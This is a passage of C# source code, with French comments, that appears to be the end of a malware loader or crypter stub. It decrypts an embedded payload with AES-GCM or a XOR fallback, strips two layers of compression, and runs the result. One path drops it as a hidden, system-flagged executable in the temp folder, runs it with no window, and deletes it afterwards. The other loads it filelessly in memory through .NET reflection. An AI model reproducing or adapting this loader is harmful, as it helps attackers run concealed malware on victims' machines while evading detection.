            byte[] actualEncrypted = new byte[encryptedData.Length - salt.Length];
            Array.Copy(encryptedData, salt.Length, actualEncrypted, 0, actualEncrypted.Length);

            // Deriver la cle
            using (Rfc2898DeriveBytes kdf = new Rfc2898DeriveBytes(_password, salt, 500000, HashAlgorithmName.SHA256))
            {
                byte[] key = kdf.GetBytes(32);

                if (true) // AES-GCM
                {
                    byte[] nonce = new byte[12];
                    Array.Copy(actualEncrypted, 0, nonce, 0, 12);
                    byte[] ciphertext = new byte[actualEncrypted.Length - 12];
                    Array.Copy(actualEncrypted, 12, ciphertext, 0, ciphertext.Length);

                    using (AesGcm aesgcm = new AesGcm(key))
                    {
                        byte[] plaintext = new byte[ciphertext.Length - 16];
                        byte[] tag = new byte[16];
                        Array.Copy(ciphertext, ciphertext.Length - 16, tag, 0, 16);
                        Array.Copy(ciphertext, 0, ciphertext, 0, ciphertext.Length - 16);
                        aesgcm.Decrypt(nonce, ciphertext, tag, plaintext);
                        return plaintext;
                    }
                }
                else
                {
                    // Fallback XOR
                    byte[] extendedKey = SHA256.Create().ComputeHash(key.Concat(key).ToArray());
                    extendedKey = extendedKey.Concat(SHA256.Create().ComputeHash(key.Reverse().Concat(key.Reverse()).ToArray())).ToArray();
                    byte[] plaintext = new byte[actualEncrypted.Length];
                    for (int i = 0; i < actualEncrypted.Length; i++)
                        plaintext[i] = (byte)(actualEncrypted[i] ^ extendedKey[i % extendedKey.Length]);
                    return plaintext;
                }
            }
        }

        private static byte[] DecompressPayload(byte[] compressedData)
        {
            using (MemoryStream input = new MemoryStream(compressedData))
            using (MemoryStream output = new MemoryStream())
            {
                for (int layer = 0; layer < 2; layer++)
                {
                    byte[] sizeBytes = new byte[4];
                    input.Read(sizeBytes, 0, 4);
                    int size = BitConverter.ToInt32(sizeBytes, 0);
                    byte[] layerData = new byte[size];
                    input.Read(layerData, 0, size);

                    if (true) // zlib
                    {
                        using (System.IO.Compression.DeflateStream deflate = new System.IO.Compression.DeflateStream(new MemoryStream(layerData), System.IO.Compression.CompressionMode.Decompress))
                        {
                            deflate.CopyTo(output);
                        }
                    }
                    else
                    {
                        output.Write(layerData, 0, layerData.Length);
                    }
                }
                return output.ToArray();
            }
        }

        private static void ExecuteStandard(byte[] exeData)
        {
            string tempPath = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N") + ".exe");
            File.WriteAllBytes(tempPath, exeData);
            SetFileAttributes(tempPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

            ProcessStartInfo psi = new ProcessStartInfo
            {
                FileName = tempPath,
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden
            };

            Process.Start(psi).WaitForExit();

            try { File.Delete(tempPath); } catch { }
        }

        private static void ExecuteFileless(byte[] exeData)
        {
            // Chargement en memoire via reflexion .NET
            try
            {
                System.Reflection.Assembly assembly = System.Reflection.Assembly.Load(exeData);
                System.Reflection.MethodInfo entryPoint = assembly.EntryPoint;

                if (entryPoint != null)
                {
                    entryPoint.Invoke(null, new object[] { new string[] { } });
                }
                else
                {
                    foreach (var type in assembly.GetTypes())
                    {
                        var method = type.GetMethod("Main", System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.NonPublic);
                        if (method != null)
                        {
                            method.Invoke(null, new object[] { new string[] { } });
                            break;
                        }
                    }
                }
            }
            catch
            {
                // Fallback sur execution standard
                ExecuteStandard(exeData);
            }
        }
    }
}